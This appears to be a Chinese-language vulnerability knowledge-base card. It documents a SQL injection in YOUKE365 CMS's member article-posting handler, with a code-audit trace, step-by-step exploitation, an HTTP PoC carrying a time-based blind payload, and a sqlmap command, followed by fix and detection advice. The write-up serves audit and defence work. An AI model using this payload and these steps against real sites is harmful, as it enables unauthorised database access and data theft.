---
id: web-generic-sqli-youke365-member-article-title-copy-from-copy-url-insert
title: YOUKE365 会员文章 saveadd 的 art_title/copy_from/copy_url 未转义直接拼进 SELECT/INSERT：censor_words 只是关键词过滤，burp 补上 cate_id 后 art_title=…' or sleep(5)# 可时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: youke365-member-article-title-copyfrom-copyurl-insert-sqli
tags:
- php
- sqli
- insert
- select
- htmlspecialchars
- code-audit
- cms
- youke365
- sqlmap
- time-blind
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: v1.0.8 Build 20180523（原文后台截图显示的版本号，作者审计的最新版）
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-20T23:39:07+08:00'
  notes: 已对照原文与图16-22核对：article.php saveadd 入口与 censor_words 关键词过滤（图16-18/20）、SELECT/INSERT sink（图19）、burp 补 cate_id 后 art_title=awa' or sleep(5)# 返回 500（图21）、sqlmap -r 布尔/时间盲注（图22）均与原文一致；affected_versions 取原文后台截图的 v1.0.8 Build 20180523。未实测。
url: /docs/web/generic/sqli/web-generic-sqli-youke365-member-article-title-copy-from-copy-url-insert/
draft: false
kb_aliases:
- YOUKE365 文章发布 SQL 注入
- member article art_title 注入
- censor_words 关键词过滤绕过
- copy_from copy_url 注入
- saveadd 注入
- cate_id 参数补全
---

## 一句话结论

YOUKE365 会员中心发布文章（`member/controller/article.php`，`$do=saveadd`）时，`$art_title = I('post.art_title')`、`$copy_from = I('post.copy_from')`、`$copy_url = I('post.copy_url')` 只过了不带 flags 的 `htmlspecialchars`（单引号不转义）甚至原样使用，随后被拼进 `SELECT art_id FROM $table WHERE art_title='$art_title'` 和 `$Db->insert($table, $art_data)`。`censor_words($options['filter_words'], $art_title)` 只是敏感词 `preg_match` 过滤，与 SQL 安全无关。页面表单不含 `cate_id`，需在 burp 里手动补上 `cate_id`；`art_title=121' or sleep(5)#` 使页面延迟，sqlmap `-r` 确认存在布尔/时间盲注。

## 原理

- **入口**（`member/controller/article.php`，图 16）：`$do = I('post.do'); if (in_array($do, array('saveadd','saveedit'))) { $cate_id = I('post.cate_id', default '', filter 'intval'); $art_title = I('post.art_title'); $copy_from = I('post.copy_from'); $copy_url = I('post.copy_url'); if (!get_magic_quotes_gpc()) { $art_content = I('post.art_content', default '', filter 'addslashes'); } else { $art_content = I('post.art_content'); } …`
  - `cate_id` 走 intval（不可注入）；`art_content` 走 `addslashes`（原文以为安全）；`art_title`/`copy_from`/`copy_url` 无有效转义。
- **校验**（图 17、20）：
  - `if ($cate_id <= 0) msgbox('请选择文章所属分类！')`，再用 `get_one_category($cate_id)` 查子分类；原表单里没有该参数，要自己补。
  - `if (empty($art_title)) … else if (!censor_words($options['filter_words'], $art_title)) msgbox('文章标题中含有非法关键词！')`。
- **censor_words 不是 SQL 过滤**（图 18）：`$keywords` 与 `$content` 非空时 `explode(',', $keywords)`，对每个词 `preg_match('/'.$val.'/i', $content)` 命中就 `checked=false`——它只查配置的敏感词（如 `sb`、`共产党`、`发票`），不处理引号。
- **Sink**（图 19）：`$art_data = array('user_id'=>…, 'cate_id'=>…, 'art_title'=>$art_title, 'copy_from'=>$copy_from, 'copy_url'=>$copy_url, 'art_content'=>…, …);`
  - `if ($do == 'saveadd') { $query = $Db->query("SELECT art_id FROM $table WHERE art_title='$art_title'"); … $Db->insert($table, $art_data); }`
  - 两处都直接拼接：SELECT 的 `WHERE art_title='$art_title'` 与 INSERT 的 `art_data`（`copy_from`/`copy_url` 原文称“没任何处理”，同样可注入）。
- **验证**（图 21、22）：`POST /member/article/act/add.html?mod=article`，body 里补 `cate_id=133`，`art_title=awa' or sleep(5)#` → 页面延迟并返回 500；`sqlmap.py -r 6.txt --dbms=mysql` 报 44 个请求、boolean-based blind（`art_title=123' AND 7606=7606 AND 'LScy'='LScy`）与 time-based blind（`art_title=123' AND SLEEP(5) AND 'splz'='splz`），后端 MySQL >= 5.0.12。
- **前提**：需要注册的会员账号（会员中心登录状态）。

## 触发条件

- 目标为 YOUKE365（原文审计 v1.0.8 Build 20180523），开放会员投稿/文章发布功能。
- 有可登录的普通会员账号（注册即可）。
- 请求里 `do=saveadd`，并手动带上合法的 `cate_id`（否则在 `$cate_id <= 0` 处被拦）；标题不能命中站点敏感词配置。
- `htmlspecialchars` 默认 flags（PHP 8.1 前）或未用 ENT_QUOTES。

## 利用步骤

1. 注册并登录会员中心，进入“发布文章”，用 burp 抓提交请求（`POST /member/article/act/add.html?mod=article`）。
2. 原文遇到一直报错：动态调试发现 `$cate_id <= 0` 校验；表单里没有 `cate_id`，在 burp 请求里加上 `cate_id=133`（当前站点存在的分类 id）后请求可达。
3. 在 `art_title` 输入 `121' or sleep(5)#` 观察延迟（或 `art_title=awa' or sleep(5)#`，图 21 的 payload 为 `awa%27+or+sleep%285%29%23`），确认注入。
4. 把 burp 请求存成 6.txt，`sqlmap.py -r 6.txt --dbms=mysql` 跑出布尔/时间盲注点（`art_title` POST 参数）；`copy_from`/`copy_url` 同样进 `$Db->insert`（原文未再单独测）。
5. 用 sqlmap 继续拿库/表/数据；原文称该 CMS 屏蔽报错，所以走盲注。

## PoC

```http
POST /member/article/act/add.html?mod=article HTTP/1.1
Host: target
Cookie: PHPSESSID=<会员会话>
Content-Type: application/x-www-form-urlencoded

art_title=awa%27+or+sleep%285%29%23&copy_from=aa&copy_url=aaaa&art_id=0&do=saveadd&cate_id=133&art_content=%3Cp%3Easdafd%3C%2Fp%3E
```

```
sqlmap.py -r 6.txt --dbms=mysql
# 命中：Parameter: art_title (POST)
#   Type: boolean-based blind  /  Type: time-based blind (MySQL >= 5.0.12)
```

## 变体与关联

- 同文章其它注入点：[[web-generic-sqli-youke365-feedback-htmlspecialchars-default-single-quote-insert]]、[[web-generic-sqli-youke365-member-login-open-id-update-set-user-type-admin]]。
- 同根因通用卡：[[web-generic-sqli-insert-htmlspecialchars-single-quote-tuple-values-readback]]。
- 变体：`$do=saveedit` 分支、`copy_from`/`copy_url` 直接进 INSERT 的利用（原文未展开）；其它 `I()` 未带 filter 的字段同理。
- 关联：YOUKE365 的其它卡 [[web-php-file-inclusion-youke365-pathinfo-array-merge-controller-traversal-require]]、[[web-php-rce-youke365-adver-etips-unescaped-cache-php-array-code-injection]]。

## 检测与防御

- 修复：`I()` 默认过滤改为 `addslashes` 或对 SQL 用参数化/预处理；`htmlspecialchars` 必须带 ENT_QUOTES；`censor_words` 不能当安全过滤用。
- 检测：会员发布接口的 `art_title`/`copy_from`/`copy_url` 中出现单引号、`sleep(`、` and ` 等；请求里携带表单外的 `cate_id`。
